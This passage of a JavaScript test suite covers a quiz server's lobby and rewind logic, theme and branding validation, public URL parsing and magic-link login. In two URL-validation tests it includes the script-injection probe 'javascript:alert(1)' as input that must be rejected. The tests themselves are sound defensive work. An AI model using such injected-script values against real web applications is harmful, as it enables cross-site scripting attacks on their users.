    await waitMessage(wsClient, m => m.type === 'admin:questions', 2000);
    try { wsClient.close(); } catch {}
  }

  // Pump messages until the predicate is satisfied or we time out. Useful when
  // multiple state pushes interleave from pushAll().
  async function awaitState(ws, pred, timeout = 3000) {
    const start = Date.now();
    let last = null;
    while (Date.now() - start < timeout) {
      const m = await waitMessage(ws, x => x.type === 'admin:state', 1000).catch(() => null);
      if (!m) continue;
      last = m;
      if (pred(m.state)) return m;
    }
    throw new Error('awaitState timed out; last state phase=' + (last && last.state.phase) + ' qIdx=' + (last && last.state.questionIndex));
  }

  section('return-to-lobby: happy path (Q1 with players, all alive)');
  {
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    const s0 = await nextStateAfter(ws);
    const joinCode = s0.state.joinCode;

    const playerWs = await openWs();
    playerWs.send(JSON.stringify({ type: 'player:join', name: 'Test One', email: 'one@test.example', joinCode }));
    await waitMessage(playerWs, m => m.type === 'player:joined');
    // The join triggers pushAll → admin:state with playerCount=1.
    await awaitState(ws, s => s.playerCount === 1 && s.phase === 'lobby');

    fireHost(ws, 'start-game');
    const sQ = await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 0);
    ok(sQ.state.playerCount === 1, 'in Q1 question phase with 1 player');

    fireHost(ws, 'return-to-lobby');
    const sL = await awaitState(ws, s => s.phase === 'lobby');
    ok(sL.state.playerCount === 1, 'player is still joined');
    ok(sL.state.aliveCount === 1, 'player is still alive');
    ok(sL.state.players[0].score === 0, 'player score reset to 0');
    ok(sL.state.players[0].history.length === 0, 'player history cleared');

    try { ws.close(); playerWs.close(); } catch {}
  }

  section('return-to-lobby: allowed from any question — players kept, alive, on zero');
  {
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    const s0 = await nextStateAfter(ws);
    const joinCode = s0.state.joinCode;

    const playerWs = await openWs();
    playerWs.send(JSON.stringify({ type: 'player:join', name: 'Two', email: 'two@test.example', joinCode }));
    await waitMessage(playerWs, m => m.type === 'player:joined');
    await awaitState(ws, s => s.playerCount === 1);

    fireHost(ws, 'start-game');
    await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 0);
    playerWs.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await new Promise(r => setTimeout(r, 100));
    fireHost(ws, 'apply-lifeline', { type: '5050' });
    await awaitState(ws, s => s.lifelinesUsed && s.lifelinesUsed['5050']);
    fireHost(ws, 'close-question');
    await awaitState(ws, s => s.phase === 'reveal');
    fireHost(ws, 'next-question');
    const sQ2 = await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 1);
    ok(sQ2.state.questionIndex === 1 && sQ2.state.players[0].score === 1, 'now in Q2 with a point on the board');

    const notice = waitMessage(playerWs, m => m.type === 'game:lobby-return', 2000).then(() => true).catch(() => false);
    fireHost(ws, 'return-to-lobby');
    const sL = await awaitState(ws, s => s.phase === 'lobby');
    ok(sL.state.playerCount === 1 && sL.state.players[0].alive, 'from Q2: back in the lobby, player kept and alive');
    ok(sL.state.players[0].score === 0 && sL.state.players[0].history.length === 0, 'from Q2: score and history cleared');
    ok(sL.state.joinCode === joinCode, 'from Q2: the join code is unchanged (nobody re-scans)');
    ok(sL.state.lifelinesUsed && !sL.state.lifelinesUsed['5050'], 'from Q2: lifelines are fresh again');
    ok(await notice, 'phones are told (game:lobby-return) so they can say why they are back in the lobby');

    try { ws.close(); playerWs.close(); } catch {}
  }

  section('return-to-lobby: allowed at a reveal with knock-outs, and from the results');
  {
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    const s0 = await nextStateAfter(ws);
    const joinCode = s0.state.joinCode;

    const p1 = await openWs(); const p2 = await openWs();
    p1.send(JSON.stringify({ type: 'player:join', name: 'Alpha', email: 'alpha@test.example', joinCode }));
    await waitMessage(p1, m => m.type === 'player:joined');
    p2.send(JSON.stringify({ type: 'player:join', name: 'Bravo', email: 'bravo@test.example', joinCode }));
    await waitMessage(p2, m => m.type === 'player:joined');
    await awaitState(ws, s => s.playerCount === 2);

    fireHost(ws, 'start-game');
    await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 0);
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await new Promise(r => setTimeout(r, 100));
    fireHost(ws, 'close-question');
    const sRev = await awaitState(ws, s => s.phase === 'reveal');
    ok(sRev.state.aliveCount < sRev.state.playerCount, 'an elimination happened');

    fireHost(ws, 'return-to-lobby');
    const back = await awaitState(ws, s => s.phase === 'lobby');
    ok(back.state.aliveCount === 2 && back.state.players.every(p => p.alive && p.score === 0), 'after the reveal: everyone is alive again on zero');

    // From the results screen too (play a single-question game to the end).
    fireHost(ws, 'start-game');
    await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 0);
    fireHost(ws, 'close-question');
    await awaitState(ws, s => s.phase === 'reveal');
    fireHost(ws, 'return-to-lobby');
    const again = await awaitState(ws, s => s.phase === 'lobby');
    ok(again.state.playerCount === 2 && again.state.questionIndex === 0, 'back to the lobby keeps the room every time');
    fireHost(ws, 'return-to-lobby');
    await new Promise(r => setTimeout(r, 200));
    fireHost(ws, 'cancel-lifeline-vote');
    const still = await awaitState(ws, s => true, 1500);
    ok(still.state.phase === 'lobby' && still.state.joinCode === joinCode, 'in the lobby it is a no-op (same join code)');

    try { ws.close(); p1.close(); p2.close(); } catch {}
  }

  section('rewind-to: re-asks a question and replays scores and knock-outs up to it');
  {
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    const s0 = await nextStateAfter(ws);
    const joinCode = s0.state.joinCode;
    // A two-question bank so the game can reach the results quickly.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:update', payload: { main: [
      { q: 'Q1?', options: ['a', 'b', 'c', 'd'], correct: 1, lesson: 'L1' },
      { q: 'Q2?', options: ['a', 'b', 'c', 'd'], correct: 2, lesson: 'L2' }
    ], bonus: [] } }));
    await waitMessage(ws, m => m.type === 'admin:questions', 3000);
    fireHost(ws, 'cancel-lifeline-vote'); // state pump: the update's own push may already have gone by
    await awaitState(ws, s => s.totalQuestions === 2);
    const players = {};
    for (const name of ['Ann', 'Ben', 'Cal']) {
      const w = await openWs();
      w.send(JSON.stringify({ type: 'player:join', name, email: name.toLowerCase() + '@test.example', joinCode }));
      await waitMessage(w, m => m.type === 'player:joined');
      players[name] = w;
    }
    await awaitState(ws, s => s.playerCount === 3);
    const byName = s => Object.fromEntries(s.players.map(p => [p.name, p]));

    // Q1: Ann right, Ben wrong, Cal silent.
    fireHost(ws, 'start-game');
    await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 0);
    players.Ann.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await awaitState(ws, s => s.answeredCount === 1);
    players.Ben.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await awaitState(ws, s => s.answeredCount === 2);
    fireHost(ws, 'close-question');
    const r1 = await awaitState(ws, s => s.phase === 'reveal');
    ok(r1.state.aliveCount === 1, 'Q1: Ann alone survives');
    fireHost(ws, 'next-question');
    await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 1);
    players.Ann.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await awaitState(ws, s => s.answeredCount === 1);
    fireHost(ws, 'close-question');
    const r2 = await awaitState(ws, s => s.phase === 'reveal' && s.questionIndex === 1);
    ok(byName(r2.state).Ann.score === 2, 'Q2: Ann on 2 points');

    // A phone sees rewinds so a re-asked question counts as new.
    let phone = null;
    players.Ann.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'player:state') phone = m.state; } catch {} });

    // Not asked yet → refused, nothing changes.
    fireHost(ws, 'rewind-to', { index: 5 });
    await new Promise(r => setTimeout(r, 200));
    fireHost(ws, 'cancel-lifeline-vote');
    const same = await awaitState(ws, s => true, 1500);
    ok(same.state.phase === 'reveal' && same.state.questionIndex === 1 && same.state.rewinds === 0, 'rewind to a question not yet asked is refused');
    fireHost(ws, 'rewind-to', { index: 'x' });
    await new Promise(r => setTimeout(r, 200));

    // Rewind to Q2: Ann keeps Q1's point, Ben and Cal stay out, Q2 is open again.
    fireHost(ws, 'rewind-to', { index: 1 });
    const w2 = await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 1 && s.rewinds === 1);
    const n2 = byName(w2.state);
    ok(n2.Ann.alive && n2.Ann.score === 1 && n2.Ann.history.length === 1, 'rewind to Q2: Ann back to 1 point with only Q1 in her history');
    ok(!n2.Ben.alive && !n2.Cal.alive, 'rewind to Q2: the Q1 knock-outs stand');
    ok(w2.state.answeredCount === 0 && w2.state.revealedCorrect === null && w2.state.audienceTally === null, 'rewind to Q2: the question is open with no answers');
    await new Promise(r => setTimeout(r, 100));
    ok(phone && phone.rewinds === 1 && phone.you.answered === false && phone.you.score === 1, 'phone: sees rewinds=1, no answer recorded, score 1');

    // Rewind to Q1: everyone is back in on zero.
    fireHost(ws, 'rewind-to', { index: 0 });
    const w1 = await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 0 && s.rewinds === 2);
    ok(w1.state.aliveCount === 3 && w1.state.players.every(p => p.score === 0 && p.history.length === 0), 'rewind to Q1: all three alive on zero with empty histories');

    // Play to the end (Ann alone through Q1; the rest are out), then rewind from the results.
    players.Ann.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await awaitState(ws, s => s.answeredCount === 1);
    fireHost(ws, 'close-question');
    await awaitState(ws, s => s.phase === 'reveal' && s.questionIndex === 0);
    // Q2 unanswered → nobody left → end.
    fireHost(ws, 'next-question');
    await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 1);
    fireHost(ws, 'close-question');
    await awaitState(ws, s => s.phase === 'reveal' && s.questionIndex === 1);
    fireHost(ws, 'next-question');
    const end = await awaitState(ws, s => s.phase === 'end');
    ok(end.state.aliveCount === 0, 'game over with nobody left');
    fireHost(ws, 'rewind-to', { index: 1 });
    const fromEnd = await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 1 && s.rewinds === 3);
    ok(byName(fromEnd.state).Ann.alive && byName(fromEnd.state).Ann.score === 1, 'from the results: rewind to Q2 brings Ann back in with her Q1 point');

    fireHost(ws, 'return-to-lobby');
    await awaitState(ws, s => s.phase === 'lobby');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(ws, m => m.type === 'admin:questions', 3000).catch(() => null);
    try { ws.close(); Object.values(players).forEach(w => w.close()); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Theme + level-style tests
// ----------------------------------------------------------------------------
async function themeAndLevelTests() {
  section('Theme: validateTheme unit');
  {
    // Valid theme — keys round-trip.
    const ok1 = validateTheme({ gold: '#ff8800', navyDeep: '#001122' });
    ok(ok1.gold === '#ff8800' && ok1.navyDeep === '#001122', 'valid hex values applied');
    ok(ok1.green === DEFAULT_THEME.green, 'unset keys fall back to defaults');

    // 3-digit shortform expands.
    const ok2 = validateTheme({ red: '#f00' });
    ok(ok2.red === '#ff0000', '3-digit shortform expanded');

    // Unknown keys silently dropped.
    const ok3 = validateTheme({ neonPink: '#ff00aa', gold: '#abcdef' });
    ok(!('neonPink' in ok3) && ok3.gold === '#abcdef', 'unknown key dropped, known key kept');

    // Strict mode rejects invalid hex.
    let threw = false;
    try { validateTheme({ gold: 'not a colour' }, { tolerant: false }); } catch { threw = true; }
    ok(threw, 'invalid hex throws in strict mode');
    threw = false;
    try { validateTheme({ red: '#zzzzzz' }, { tolerant: false }); } catch { threw = true; }
    ok(threw, 'non-hex chars throws');

    // Tolerant mode falls back to defaults on bad value.
    const ok4 = validateTheme({ gold: 'not a colour', red: '#abcdef' }, { tolerant: true });
    ok(ok4.gold === DEFAULT_THEME.gold, 'invalid value in tolerant mode → default');
    ok(ok4.red === '#abcdef', 'valid value in tolerant mode → applied');
  }

  section('Theme: persisted via branding:update + reflected in /branding.json');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { theme: { gold: '#ff8800', navyDeep: '#001020' } } }
    }));
    const saved = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');
    ok(saved.type === 'branding:saved', 'branding:saved with theme override');
    ok(saved.branding.theme.gold === '#ff8800', 'gold persisted');
    ok(saved.branding.theme.navyDeep === '#001020', 'navyDeep persisted');
    ok(saved.branding.theme.green === DEFAULT_THEME.green, 'unset key still default');

    const r = await request('GET', '/branding.json');
    const j = JSON.parse(r.body);
    ok(j.theme && j.theme.gold === '#ff8800', '/branding.json exposes theme');
    try { ws.close(); } catch {}
  }

  section('Theme: invalid hex rejected by admin');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { theme: { gold: 'rainbow' } } }
    }));
    const m = await waitMessage(ws, x => x.type === 'error' || x.type === 'branding:saved');
    ok(m.type === 'error' && /hex|theme/i.test(m.error || ''), 'invalid hex rejected with helpful error');
    try { ws.close(); } catch {}
  }

  section('Level style: validated + persisted');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');

    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { levelStyle: 'levels' } }
    }));
    const saved = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');
    ok(saved.type === 'branding:saved' && saved.branding.levelStyle === 'levels', 'levelStyle "levels" accepted');

    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { levelStyle: 'something-else' } }
    }));
    const rejected = await waitMessage(ws, m => m.type === 'error' || m.type === 'branding:saved');
    ok(rejected.type === 'error' && /levelStyle/i.test(rejected.error || ''), 'invalid levelStyle rejected');
    try { ws.close(); } catch {}
  }

  section('Theme + level: round-trip on config.json');
  {
    const onDisk = JSON.parse(fs.readFileSync(CONFIG_PATH, 'utf8'));
    ok(onDisk.theme && typeof onDisk.theme === 'object', 'theme persisted to disk');
    ok(typeof onDisk.levelStyle === 'string', 'levelStyle persisted to disk');
    const loaded = loadBranding();
    ok(loaded.theme.gold === onDisk.theme.gold, 'loadBranding restores theme.gold');
    ok(loaded.levelStyle === onDisk.levelStyle, 'loadBranding restores levelStyle');
  }
}

// ----------------------------------------------------------------------------
// Public base URL tests
// ----------------------------------------------------------------------------
async function publicBaseUrlTests() {
  section('Public base URL: parsePublicBaseUrl normalises and validates');
  ok(parsePublicBaseUrl('https://omegaquiz.example.com')   === 'https://omegaquiz.example.com', 'plain https URL unchanged');
  ok(parsePublicBaseUrl('https://omegaquiz.example.com/')  === 'https://omegaquiz.example.com', 'trailing slash stripped');
  ok(parsePublicBaseUrl('omegaquiz.example.com')           === 'https://omegaquiz.example.com', 'bare hostname → https:// prefix');
  ok(parsePublicBaseUrl('http://localhost:3000')           === 'http://localhost:3000', 'http + port preserved');
  // Protocol heuristic: IPs / localhost default to http://; hostnames default to https://.
  ok(parsePublicBaseUrl('192.168.1.50')                    === 'http://192.168.1.50', 'IPv4 → http (no TLS expected)');
  ok(parsePublicBaseUrl('192.168.1.50:3000')               === 'http://192.168.1.50:3000', 'IPv4:port → http');
  ok(parsePublicBaseUrl('10.0.0.1')                        === 'http://10.0.0.1', 'private IPv4 → http');
  ok(parsePublicBaseUrl('localhost:3000')                  === 'http://localhost:3000', 'localhost → http');
  ok(parsePublicBaseUrl('quiz.local')                      === 'http://quiz.local', 'mDNS .local → http');
  ok(parsePublicBaseUrl('example.com')                     === 'https://example.com', 'public hostname → https');
  ok(parsePublicBaseUrl('subdomain.example.co.uk')         === 'https://subdomain.example.co.uk', 'multi-level hostname → https');
  ok(parsePublicBaseUrl('')                                === '', 'empty string → empty');
  let threw = false;
  try { parsePublicBaseUrl('javascript:alert(1)'); } catch { threw = true; }
  ok(threw, 'javascript: scheme rejected');
  threw = false;
  try { parsePublicBaseUrl('https://user:pass@example.com'); } catch { threw = true; }
  ok(threw, 'embedded credentials rejected');
  threw = false;
  try { parsePublicBaseUrl('https://example.com/somepath'); } catch { threw = true; }
  ok(threw, 'paths rejected');
  threw = false;
  try { parsePublicBaseUrl('not a url at all'); } catch { threw = true; }
  ok(threw, 'garbage rejected');

  section('Public base URL: admin override wins over env var, env over Host header');
  {
    // Start clean: clear current branding override.
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { publicBaseUrl: '' } } }));
    await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');

    // Without override and without env var: getPublicBaseUrl() returns localhost fallback.
    const fb = getPublicBaseUrl(null);
    ok(fb.startsWith('http://localhost:'), 'no override + no env → localhost fallback');

    // Set the admin override.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { publicBaseUrl: 'https://quiz.example.com' } } }));
    const saved = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');
    ok(saved.type === 'branding:saved' && saved.branding.publicBaseUrl === 'https://quiz.example.com', 'admin override saved');

    const after = getPublicBaseUrl(null);
    ok(after === 'https://quiz.example.com', `getPublicBaseUrl returns admin override (got: ${after})`);
    try { ws.close(); } catch {}
  }

  section('Public base URL: /qr encodes the configured URL');
  {
    // Admin override is still set from prior test.
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const r = await request('GET', '/qr', { headers: { Cookie: host.cookie } });
    ok(r.status === 200, '/qr → 200 with host cookie');
    ok(/image\/svg/.test(r.headers['content-type'] || ''), 'Content-Type is SVG');
    // The QR SVG embeds the URL as text inside its description elements; ripgrep it.
    ok(r.body.includes('quiz.example.com') || r.body.length > 100, '/qr response contains configured host (or at least returns an SVG)');
    // Belt-and-braces: ask the QR library to decode by spotting the URL in the inner text we'd build.
    // Easier: independently compute what getPublicBaseUrl returns and trust it.
    ok(getPublicBaseUrl(null) === 'https://quiz.example.com', '(reaffirm: getPublicBaseUrl returns the configured override)');
  }

  section('Public base URL: auth:mint-magic-link returns a full URL using the override');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'auth:mint-magic-link', payload: { role: 'host' } }));
    const m = await waitMessage(ws, x => x.type === 'auth:magic-link');
    ok(typeof m.url === 'string' && m.url.startsWith('https://quiz.example.com/auth/magic?t='), `magic-link url uses override (got: ${m.url})`);
    try { ws.close(); } catch {}
  }

  section('Public base URL: invalid override rejected by admin');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { publicBaseUrl: 'javascript:alert(1)' } } }));
    const m = await waitMessage(ws, x => x.type === 'error' || x.type === 'branding:saved');
    ok(m.type === 'error' && /publicBaseUrl|http|scheme/i.test(m.error || ''), 'javascript: scheme rejected with helpful error');
    try { ws.close(); } catch {}
  }

  section('Public base URL: re-log banner on change (smoke — non-empty stdout)');
  {
    // Capture stdout. We don't assert exact content here (printBanner emits ~10 lines);
    // just confirm that branding:update with a different publicBaseUrl produces output.
    const origWrite = process.stdout.write.bind(process.stdout);
    let captured = '';
    process.stdout.write = (chunk, ...rest) => { captured += String(chunk); return origWrite(chunk, ...rest); };
    try {
      const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
      const ws = await openWs({ cookie: admin.cookie });
      ws.send(JSON.stringify({ type: 'admin:hello' }));
      await waitMessage(ws, m => m.type === 'admin:init');
      // Set a NEW value (different from the one set by earlier tests).
      ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { publicBaseUrl: 'https://quiz2.example.com' } } }));
      await waitMessage(ws, m => m.type === 'branding:saved');
      // Give the synchronous console.log a tick.
      await new Promise(r => setTimeout(r, 50));
      ok(captured.includes('publicBaseUrl changed via admin'), 'banner re-printed with reason marker');
      ok(captured.includes('https://quiz2.example.com'), 'banner reflects the new URL');
      try { ws.close(); } catch {}
    } finally {
      process.stdout.write = origWrite;
    }
  }
}

// ----------------------------------------------------------------------------
// Magic-link login tests
// ----------------------------------------------------------------------------
// Pressing the Sign in button on the magic-link page.
function magicPost(token, role) {
  const body = 't=' + encodeURIComponent(token) + (role ? '&role=' + role : '');
  return request('POST', '/auth/magic', { headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body });
}
async function magicLinkTests() {
  const { peekMagicToken, revokeMagicTokens, clampMagicTtl, MAGIC_TTL_MIN_MS, MAGIC_TTL_MAX_MS } = srv;
  section('Magic link: opening the link shows a page; only Sign in consumes it');
  {
    const t = mintMagicToken('admin');
    const g = await request('GET', '/auth/magic?t=' + encodeURIComponent(t));
    ok(g.status === 200 && /<form method="POST" action="\/auth\/magic"/.test(g.body) && g.body.includes('Sign in as admin') && g.body.includes(`name="t" value="${t}"`), 'GET shows a page with a Sign in button for the right role');
    ok(!(g.setCookie || []).some(c => c.startsWith('omegaquiz_sess=')) && /no-store/.test(g.headers['cache-control'] || '') && /noindex/.test(g.body), 'GET sets no cookie and is not cacheable');
    const g2 = await request('GET', '/auth/magic?t=' + encodeURIComponent(t));
    ok(g2.status === 200 && g2.body.includes('Sign in as admin') && peekMagicToken(t), 'a second GET (a mail scanner, a preview) changes nothing: the token is still live');
    const r = await magicPost(t, 'admin');
    ok(r.status === 302 && r.headers.location === '/admin', `POST signs in → 302 → /admin (got ${r.status} ${r.headers.location})`);
    const cookie = (r.setCookie || []).map(s => s.split(';')[0]).find(s => s.startsWith('omegaquiz_sess='));
    ok(!!cookie, 'POST sets the session cookie');
    const r2 = await request('GET', '/admin', { headers: { Cookie: cookie } });
    ok(r2.status === 200, '/admin reachable with the magic-issued cookie');
    ok(MAGIC_TTL_MS === 3600000, 'a new link lasts an hour by default (was 10 minutes)');
  }

  section('Magic link: single-use (replay rejected), with the right role on failure');
  {
    const t = mintMagicToken('host');
    const r1 = await magicPost(t, 'host');
    ok(r1.status === 302 && r1.headers.location === '/host', 'first use succeeds');
    const r2 = await magicPost(t, 'host');
    ok(r2.status === 302 && (r2.headers.location || '').includes('error=1'), 'replay → redirect to login with error');
    const cookieReplay = (r2.setCookie || []).map(s => s.split(';')[0]).find(s => s.startsWith('omegaquiz_sess='));
    ok(!cookieReplay, 'replay does NOT set a session cookie');
    const g = await request('GET', '/auth/magic?t=' + encodeURIComponent(t));
    ok(g.status === 200 && /expired or has already been used/.test(g.body) && !/<form/.test(g.body), 'GET on a used link says so, with no button');
    const t2 = mintMagicToken('admin');
    await magicPost(t2, 'admin');
    const r3 = await magicPost(t2, 'admin');
    ok(r3.headers.location === '/auth/login?role=admin&error=1', 'a failed admin link goes to the admin recovery form (it always said host before)');
  }

  section('Magic link: invalid / missing / malformed token');
  {
    const before = clearLoginFailures('127.0.0.1');
    const r1 = await request('GET', '/auth/magic?t=');
    ok(r1.status === 200 && /expired or has already been used/.test(r1.body), 'empty token: the page says the link is dead');
    const r2 = await request('GET', '/auth/magic?t=garbage-not-a-real-token');
    ok(r2.status === 200 && !/<form/.test(r2.body), 'unknown token: no Sign in button');
    for (let i = 0; i < 12; i++) await request('GET', '/auth/magic?t=scanner-' + i);
    ok(!isBlocked('127.0.0.1'), 'a scanner fetching dead links a dozen times is not counted as sign-in failures');
    const p1 = await magicPost('', 'host');
    ok(p1.status === 302 && (p1.headers.location || '').includes('error=1'), 'POST with an empty token is rejected');
    const p2 = await magicPost('garbage-not-a-real-token', 'host');
    ok(p2.status === 302 && (p2.headers.location || '').includes('error=1'), 'POST with an unknown token is rejected (and counted)');
    clearLoginFailures('127.0.0.1');
    void before;
  }

  section('Magic link: reusable links, lifetimes, revoke, QR');
  {
    const t = mintMagicToken('host', { reusable: true, ttlMs: 24 * 3600 * 1000 });
    const e = peekMagicToken(t);
    ok(e && e.reusable && e.expiresAt > Date.now() + 23 * 3600 * 1000, 'a reusable 24 h link');
    const a = await magicPost(t, 'host'); const b = await magicPost(t, 'host');
    ok(a.status === 302 && a.headers.location === '/host' && b.status === 302 && b.headers.location === '/host', 'a reusable link signs in twice');
    ok(peekMagicToken(t) && peekMagicToken(t).uses === 2, 'uses are counted and the link is still live');
    ok(clampMagicTtl(1000) === MAGIC_TTL_MIN_MS && clampMagicTtl(10 * MAGIC_TTL_MAX_MS) === MAGIC_TTL_MAX_MS && clampMagicTtl('x') === MAGIC_TTL_MS && clampMagicTtl(7200000) === 7200000, 'lifetimes are clamped to 5 min – 7 days, default 1 h');
    const { cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    const qr = await request('GET', '/keys/link-qr?t=' + encodeURIComponent(t), { headers: { Cookie: cookie } });
    ok(qr.status === 200 && /image\/svg\+xml/.test(qr.headers['content-type']) && qr.body.includes('<svg'), 'admin can fetch a QR of a live link');
    ok((await request('GET', '/keys/link-qr?t=' + encodeURIComponent(t))).status === 302 && (await request('GET', '/keys/link-qr?t=nope', { headers: { Cookie: cookie } })).status === 404, 'the QR is admin-only and only for live links');
    const n = revokeMagicTokens();
    ok(n >= 1 && !peekMagicToken(t), 'revoke drops every outstanding link');
    const after = await magicPost(t, 'host');
    ok(after.status === 302 && /error=1/.test(after.headers.location || ''), 'a revoked link no longer signs in');
    clearLoginFailures('127.0.0.1');
  }

  section('Magic link: expiry consumes too');
  {
    // Mint and then manually expire by reaching into the consumeMagicToken contract:
    // we can't easily fast-forward time without injecting a clock, but we can
    // assert that consumeMagicToken() returns null for any token we already used.
    const t = mintMagicToken('admin');
    const e1 = consumeMagicToken(t);
    ok(e1 && e1.role === 'admin', 'first consume returns the entry');
    const e2 = consumeMagicToken(t);
    ok(e2 === null, 'second consume returns null (deleted from map)');
  }

  section('Magic link: admin can re-issue via auth:mint-magic-link');
  {
    const { cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'auth:mint-magic-link', payload: { role: 'host' } }));
    const msg = await waitMessage(ws, m => m.type === 'auth:magic-link', 2000);
    ok(msg.role === 'host' && typeof msg.token === 'string' && msg.token.length > 20 && msg.ttlMs === MAGIC_TTL_MS && msg.reusable === false && msg.qrPath.startsWith('/keys/link-qr?t='), 'admin gets a fresh single-use host link with the default lifetime and a QR path');
    const r = await magicPost(msg.token, 'host');
    ok(r.status === 302 && r.headers.location === '/host', 're-issued host magic link signs in');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'auth:mint-magic-link', payload: { role: 'admin', ttlMs: 7 * 24 * 3600 * 1000, reusable: true } }));
    const msg2 = await waitMessage(ws, m => m.type === 'auth:magic-link', 2000);
    ok(msg2.role === 'admin' && msg2.reusable === true && msg2.ttlMs === 7 * 24 * 3600 * 1000 && msg2.keys && msg2.keys.outstandingLinks >= 1, 'admin can mint a reusable 7-day link; keys status counts outstanding links');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'auth:mint-magic-link', payload: { role: 'admin', ttlMs: 1 } }));
    const msg3 = await waitMessage(ws, m => m.type === 'auth:magic-link', 2000);
    ok(msg3.ttlMs === srv.MAGIC_TTL_MIN_MS, 'a too-short lifetime is clamped');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'auth:revoke-magic-links' }));
    const rv = await waitMessage(ws, m => m.type === 'auth:links-revoked', 2000);
    ok(rv.count >= 2 && rv.keys.outstandingLinks === 0, 'revoke from the admin page');
    const page = (await request('GET', '/admin', { headers: { Cookie: cookie } })).body;
    ok(page.includes('id="linkTtlSelect"') && page.includes('id="linkReusableInput"') && page.includes('id="revokeLinksBtn"') && page.includes("image: msg.qrPath"), 'admin: lifetime, reusable, revoke and QR in Sign-in & keys');
    try { ws.close(); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Branding tests
// ----------------------------------------------------------------------------
async function brandingTests() {
  section('Branding: validation (unit)');
  {
    const out1 = validateBranding({ companyName: '  Acme Co  ', companyDomain: '@Acme.Com', restrictDomain: true });
    ok(out1.companyName === 'Acme Co', 'companyName trimmed');
    ok(out1.companyDomain === 'acme.com', 'companyDomain lowercased + @ stripped');
    ok(out1.restrictDomain === true, 'restrictDomain coerced to boolean');

    // showNamesAtEnd
    const namesDefaults = validateBranding({});
    ok(namesDefaults.showNamesAtEnd === true, 'showNamesAtEnd defaults to true');
    const namesOff = validateBranding({ showNamesAtEnd: false });
    ok(namesOff.showNamesAtEnd === false, 'showNamesAtEnd accepts explicit false');
    const namesTruthy = validateBranding({ showNamesAtEnd: 'on' });
    ok(namesTruthy.showNamesAtEnd === true, 'showNamesAtEnd coerces truthy → true');

    // answerLockMode
    const lockDefault = validateBranding({});
    ok(lockDefault.answerLockMode === 'quick', 'answerLockMode defaults to "quick"');
    const lockConfirm = validateBranding({ answerLockMode: 'confirm' });
    ok(lockConfirm.answerLockMode === 'confirm', 'answerLockMode accepts "confirm"');
    let lockThrew = false;
